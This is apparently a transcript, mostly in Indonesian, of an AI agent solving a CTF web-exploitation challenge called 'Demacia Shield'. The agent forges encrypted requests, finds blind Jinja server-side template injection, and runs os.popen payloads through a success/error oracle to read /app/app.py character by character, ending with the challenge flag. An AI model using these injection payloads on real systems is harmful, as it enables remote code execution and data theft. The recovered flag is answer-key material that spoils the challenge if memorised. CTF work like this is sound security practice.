› okehhh chall lain aja lahh pantekkk, kategori nya adalah web exploitation dengan judul demacia shield deskripsi nya adalah:

  "

  In the kingdom of Demacia, a magical defense system called the Demacia Shield protects the kingdom's secret data. As a spy from

  Noxus, your mission is to breach Demacia's defenses and steal the kingdom's hidden secrets.

  "

  web yang diberikan:http://challctf.find-it.id:7401

  isi web:

  "

  "

⚠ Heads up, you have less than 25% of your weekly limit left. Run /status for a breakdown.

• Saya akan inspeksi aplikasi web itu dulu: cek respons halaman utama, lihat endpoint yang muncul, lalu identifikasi vektor exploit

  yang paling masuk akal sebelum mencoba payload.

• Searching the web

• Searched

• Ran Invoke-WebRequest \-UseBasicParsing 'http://challctf.find-it.id:7401' | Select-Object \-ExpandProperty Content

  └ \<\!DOCTYPE html\>

    \<html lang="en"\>

› Demacia Crest

  Demacia

  Shield Protocol

  Justice and Honor

  Petricite-Enhanced Vanguard Security

  Vanguard Verification

  Solve the cipher to prove you are no mage.

  29 \- 85 \= ?

  \-54

  Verify

  System Decree

  ✗ Wrong answer

  For Demacia

  "Ignorance is fatal."

• Saya sudah dapat halaman utamanya. Berikutnya saya bongkar bundle JS untuk cari logika verifikasi dan endpoint backend yang

  dipanggil, supaya eksploitnya presisi dan bukan trial-and-error buta.

• Running Invoke-WebRequest \-UseBasicParsing 'http://challctf.find-it.id:7401/assets/index-e09ff791.js' | Select-Object \-ExpandPrope

  │ rty Content

• Ran Invoke-WebRequest \-UseBasicParsing 'http://challctf.find-it.id:7401/assets/index-1ccac82b.css' | Select-Object \-ExpandProperty

  │ Content

  └ @import"https://fonts.googleapis.com/css2?

    family=Cinzel:wght@400;600;700;800\&family=Inter:wght@300;400;500;600\&display=swap";\*,:before,:after{--tw-border-spacing-x:

    … \+115 lines (ctrl \+ t to view transcript)

  └ (function(){const D=document.createElement("link").relList;if(D&\&D.supports&\&D.supports("modulepreload"))return;for(const u of

    document.querySelectorAll('link\[rel="modulepreload"\]'))e(u);new MutationObserver(u=\>{for(const h of

    … \+305 lines (ctrl \+ t to view transcript)

    class Kx extends xx{constructor(D){super(),ex(this,D,Nx,Tx,Ke,{})}}new Kx({target:document.getElementById("app")});

─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

• Bundle JS sudah cukup informatif: ada tiga endpoint, filter karakter hanya di client, dan /api/analyze menerima ciphertext AES-CBC

  dengan key/IV yang diturunkan dari answer:session\_seed. Sekarang saya interaksi langsung ke API untuk ambil session valid, lalu uji

  │ nvertTo-Json \-Compress

  └ {"challenge":"26 \+ 26","hint":"Solve the math problem to get your encryption

    keys","session\_id":"0e4df987309248352055b839a1db75b2","session\_seed":"43d1cde11aa802fa"}

• Ran Invoke-RestMethod \-Method Get \-Uri 'http://challctf.find-it.id:7401/api/init' | ConvertTo-Json \-Compress

• Ran $init \= Invoke-RestMethod \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'application/json' \-Body '

  │ {}';

  │ $answer \= 52;

  │ … \+20 lines

─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

• Ada detail kecil di PowerShell soal interpolasi string dengan :. Saya perbaiki itu dan lanjut uji end-to-end ke /api/analyze

  memakai ciphertext yang dibentuk sama persis seperti frontend.

• Ran $init \= Invoke-RestMethod \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'application/json' \-Body '

  │ {}';

  │ $answer \= 52;

  │ … \+20 lines

• Ran $init \= Invoke-RestMethod \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'application/json' \-Body '

  │ {}';

  │ $expr \= $init.challenge \-replace ' ', '';

  │ … \+22 lines

• Ran $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │ $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'application

  │ /json' \-Body '{}';

  │ … \+23 lines

  └ {"challenge":"54 \- 25","hint":"Solve the math problem to get your encryption

    keys","session\_id":"7ff8a0cde02a0a6353d48c044bc81957","session\_seed":"a4f7ef71a8c3c7b1"}

    {"key\_hint":"95f02b5b","message":"Session initialized. You can now analyze

    data.","session\_id":"7ff8a0cde02a0a6353d48c044bc81957","status":"verified"}

    {"message":"Analysis completed successfully ✓","processed":4,"status":"success","timestamp":1777724358}

• Ran function Enc($plaintext){

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+28 lines

• Ran function Test($plaintext){

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+20 lines

─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

• Server memang mengeksekusi template, tapi hasilnya tidak dipantulkan. Respons success vs E\_PROCESSING memberi oracle buta yang

  cukup buat exfiltration. Saya sekarang uji gadget Jinja yang tersedia untuk pivot ke Python/OS.

  └ {{1/(cycler is defined)}} \=\> success

    {{1/(lipsum is defined)}} \=\> success

    … \+4 lines (ctrl \+ t to view transcript)

    {{1/((lipsum.\_\_globals\_\_ is defined)|int)}} \=\> success

  │ … \+22 lines

  └ {{1/(( 'flag' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('ls /').read() )|int)}} \=\> False

    {{1/(( 'flag' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('ls').read() )|int)}} \=\> False

    {{1/(( 'app' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('ls /').read() )|int)}} \=\> True

    {{1/(( 'home' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('ls /').read() )|int)}} \=\> True

  │ … \+20 lines

  └ At line:18 char:68

    \+ ... c' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen(\\"$cmd\\").read() )|int)}}"

    … \+7 lines (ctrl \+ t to view transcript)

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+20 lines

  └ /app \=\> True

    /home \=\> True

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+20 lines

  └ /flag \=\> True

    /flag.txt \=\> True

    … \+4 lines (ctrl \+ t to view transcript)

    /home/flag \=\> True

  │ … \+20 lines

  └ P1 \=\> False

    P2 \=\> False

    {{1/(( 'ZZZZ\_NOT\_REAL\_123' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('cat /flag 2\>/dev/null').read() )|int)}}

    {{1/(( 'FindITCTF' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('cat /flag 2\>/dev/null').read() )|int)}}

  └ find /app \-maxdepth 3 \-iname 'flag\*' \-type f 2\>/dev/null \=\> True

    find /home \-maxdepth 4 \-iname 'flag\*' \-type f 2\>/dev/null \=\> True

    find /tmp \-maxdepth 3 \-iname 'flag\*' \-type f 2\>/dev/null \=\> True

    find / \-maxdepth 2 \-iname '\*flag\*' \-type f 2\>/dev/null \=\> True

─ Worked for 2m 24s ─────────────────────────────────────────────────────────────────────────────────────────────────────────────────

• Saya sudah dapat oracle yang stabil dan indikator bahwa string FindITCTF{ memang ada di filesystem target. Sekarang tinggal exfil

  buta baris hasil grep satu per satu sampai flag lengkap keluar.

  └ /

    //

    … \+117 lines (ctrl \+ t to view transcript)

    //////////////////////////////://///////////////////////////////////////////////////////////////////////////////////////

    FINAL=//////////////////////////////://///////////////////////////////////////////////////////////////////////////////////////

  └ cycler.\_\_init\_\_.\_\_globals\_\_.os.popen("printf abc").read().startswith("a") \=\> True

    cycler.\_\_init\_\_.\_\_globals\_\_.os.popen("printf abc").read().startswith("ab") \=\> True

    … \+3 lines (ctrl \+ t to view transcript)

    cycler.\_\_init\_\_.\_\_globals\_\_.os.popen("printf abc").read()\[1\]=="b" \=\> True

    cycler.\_\_init\_\_.\_\_globals\_\_.os.popen("printf abc").read()\[2\]=="c" \=\> True

  └ /

    //

    … \+142 lines (ctrl \+ t to view transcript)

    FINAL=///////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////

    /////////////////

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+33 lines

• Ran function RawOracle($payload){

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+23 lines

• Ran function OracleEq($cmd, $index, $char){

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+32 lines

  └ /

• Ran $cmd='printf /app'; $index=1; $char='a'; $expr \= ("cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('$cmd').read()\[$index\]=='$char'");

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+32 lines

• Ran function OracleEq($cmd, $index, $char){

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+32 lines

  └ (no output)

─ Worked for 10m 21s ────────────────────────────────────────────────────────────────────────────────────────────────────────────────

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+18 lines

  └ p1 success

    p2 success

  │ … \+21 lines

  └ {{1/(( 'flag' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('cat /app/app.py').read() )|int)}} \=\> error

    {{1/(( 'FindITCTF' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('cat /app/app.py').read() )|int)}} \=\> success

    {{1/(( 'app.secret\_key' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('cat /app/app.py').read() )|int)}} \=\> success

    {{1/(( '/flag' in cycler.\_\_init\_\_.\_\_globals\_\_.os.popen('cat /app/app.py').read() )|int)}} \=\> error

─ Worked for 1m 23s ─────────────────────────────────────────────────────────────────────────────────────────────────────────────────

• Ada indikasi sangat bagus: string FindITCTF sudah ada di /app/app.py. Jadi saya tidak perlu nyisir filesystem lagi; saya tarik

  langsung baris yang memuat flag dari source aplikasi.

  └ FINAL=

• Ran function Raw($payload){

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

• Ran function OracleEq($cmd, $index, $char){

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+32 lines

  └ F

    FL

    … \+6 lines (ctrl \+ t to view transcript)

    FLAG \= os

    FINAL=FLAG \= os

• Ran function OracleEq($cmd, $index, $char){

  │   $ws \= New-Object Microsoft.PowerShell.Commands.WebRequestSession;

  │   $init \= Invoke-RestMethod \-WebSession $ws \-Method Post \-Uri 'http://challctf.find-it.id:7401/api/init' \-ContentType 'applicati

  │ … \+32 lines

• Ran function OracleEq($cmd, $index, $char){

  │   for($attempt=0; $attempt \-lt 3; $attempt++){

  │     try {

  │ … \+37 lines

  └ FLAG \= os.getenv("FLA

    FLAG \= os.getenv("FLAG

    … \+13 lines (ctrl \+ t to view transcript)

    FLAG \= os.getenv("FLAG", "FindITCTF{

    FLAG \= os.getenv("FLAG", "FindITCTF{d

─ Worked for 8m 48s ─────────────────────────────────────────────────────────────────────────────────────────────────────────────────

• Default fallback flag sudah mulai keluar dari source: FLAG \= os.getenv("FLAG", "FindITCTF{d... Jadi tinggal lanjutan isi flag di

  dalam string itu.

• Ran function OracleEq($cmd, $index, $char){

  │   for($attempt=0; $attempt \-lt 3; $attempt++){

  │     try {

  │ … \+37 lines

  └ FLAG \= os.getenv("FLAG", "FindITCTF{d3

    FLAG \= os.getenv("FLAG", "FindITCTF{d3m

    … \+12 lines (ctrl \+ t to view transcript)

    FLAG \= os.getenv("FLAG", "FindITCTF{d3m4c14\_sh13ld\_b

    FINAL=FLAG \= os.getenv("FLAG", "FindITCTF{d3m4c14\_sh13ld\_b

• Ran function OracleEq($cmd, $index, $char){

  │   for($attempt=0; $attempt \-lt 3; $attempt++){

  │     try {

  │ … \+37 lines

  └ FLAG \= os.getenv("FLAG", "FindITCTF{d3m4c14\_sh13ld\_bl

    FLAG \= os.getenv("FLAG", "FindITCTF{d3m4c14\_sh13ld\_bl1

    … \+15 lines (ctrl \+ t to view transcript)

    FLAG \= os.getenv("FLAG", "FindITCTF{d3m4c14\_sh13ld\_bl1nd\_sst1\_pwn3d}")

    FINAL=FLAG \= os.getenv("FLAG", "FindITCTF{d3m4c14\_sh13ld\_bl1nd\_sst1\_pwn3d}")

─ Worked for 9m 39s ─────────────────────────────────────────────────────────────────────────────────────────────────────────────────

• Flag-nya:

  FindITCTF{d3m4c14\_sh13ld\_bl1nd\_sst1\_pwn3d}

  Jalur exploit-nya:

  \- frontend cuma blacklist karakter di client, bukan server

  \- /api/analyze menerima ciphertext yang bisa kita bentuk sendiri setelah solve /api/init dan /api/verify

  \- backend mengeksekusi input sebagai Jinja template, jadi ada blind SSTI

  \- saya pakai oracle success vs error untuk baca source /app/app.py karakter per karakter

  \- dari source keluar baris:

    FLAG \= os.getenv("FLAG", "FindITCTF{d3m4c14\_sh13ld\_bl1nd\_sst1\_pwn3d}")

  Kalau mau, saya bisa lanjut bantu chall berikutnya juga.

